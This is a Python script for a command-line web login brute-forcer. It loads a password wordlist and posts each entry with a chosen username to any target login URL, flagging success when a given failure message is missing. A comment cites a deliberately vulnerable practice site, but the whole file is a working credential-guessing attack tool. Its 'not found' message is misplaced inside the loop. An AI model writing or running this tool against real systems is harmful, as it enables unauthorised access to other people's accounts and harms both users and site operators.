import requests
import sys
import argparse
from colorama import Fore,Style,init

#Initialize Coloroma
init(autoreset=True)

def get_arguments():
    """ 
    Parses command line arguments
    """
    parser = argparse.ArgumentParser(description="Web login Brute-Forcer")
    parser.add_argument("-u","--url",dest="target_url",help="Target Login URL")
    parser.add_argument("-l","--login",dest="username",help="Username to target")
    parser.add_argument("-w","--wordlist",help="Path to password list")
    parser.add_argument("-e","--error", dest="error_msg",help="String that indicates login FAILURE")

    options = parser.parse_args()
    if not options.target_url or not options.wordlist or not options.username or not options.error_msg:
        parser.error("[-] Please specify URL(-u), Username(-l), Wordlist(-w) and Error message(-e) ")
    return options

def brute_force(target_url,username,wordlist_path,error_msg):
    """
    Magic login loop. Reads password and sends POST requests.
    """
    try:
        with open(wordlist_path,"r") as f:
            passwords = [line.strip() for line in f.readlines()]
    except FileNotFoundError:
        print(f"{Fore.RED}[-] Wordlist file not found!{Style.RESET_ALL}")
        sys.exit(1)

    print(f"{Fore.CYAN}[*] Starting Brute-Force on:{target_url} {Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Target user: {username}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Loaded {len(passwords)} passswords.{Style.RESET_ALL}")
    print("-"*30)
    for password in passwords:
        # Create the payload dictionary.
        # CRITICAL: The keys 'uname' and 'pass' depend on the specific target website.
        # For 'testphp.vulnweb.com', the fields are 'uname' and 'pass'
        # For other sites, inspect(F12) and find the correct input names.
        data_payload=  {
            "uname" : username,
            "pass" : password,
            "login" : "submit" # Sometimes required if the button has a name
        }
        try:
            response = requests.post(target_url,data=data_payload)
            #Check the logic.
            # If the "Error Message" is NOT in the response, it means we likely succeeded.
            if error_msg not in response.text:
                print(f"{Fore.GREEN}[+]PASSWORD FOUND!{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+]Username: {username}{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+]Password: {password}{Style.RESET_ALL}")
                return
        except requests.exceptions.RequestException:
            print(f"\n{Fore.RED}[!] Connection Error. Skipping...{Style.RESET_ALL}")

        print(f"\n{Fore.RED}[-] Password not found in the list.{Style.RESET_ALL}")

if __name__ == "__main__":
    options = get_arguments()
    brute_force(options.target_url, options.username, options.wordlist,options.error_msg)
